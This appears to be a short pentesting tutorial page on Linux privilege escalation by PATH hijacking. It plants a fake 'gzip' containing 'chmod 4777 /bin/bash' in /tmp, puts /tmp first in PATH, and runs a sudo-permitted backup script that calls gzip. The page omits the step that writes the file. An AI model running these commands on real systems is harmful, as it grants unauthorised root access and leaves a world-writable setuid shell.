---
icon: route
---

# PATH Hijacking (gzip) - Linux Privilege Escalation

### **Path diversion (gzip)**

We list the sudo permissions:

```bash
sudo -l
```

We find an executable script as root using `gzip` without absolute path.

<figure><img src="../../.gitbook/assets/image (667).png" alt=""><figcaption></figcaption></figure>

#### **Create a malicious binary**

We create a malicious `gzip` file in `/tmp/`:

```bash
chmod 4777 /bin/bash
```

We modify the variable `PATH` to prioritise `/tmp/`:

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../.gitbook/assets/image (668).png" alt=""><figcaption></figcaption></figure>

We run the script as root:

```bash
sudo /opt/scripts/access_backup.sh
```

<figure><img src="../../.gitbook/assets/image (669).png" alt=""><figcaption></figcaption></figure>
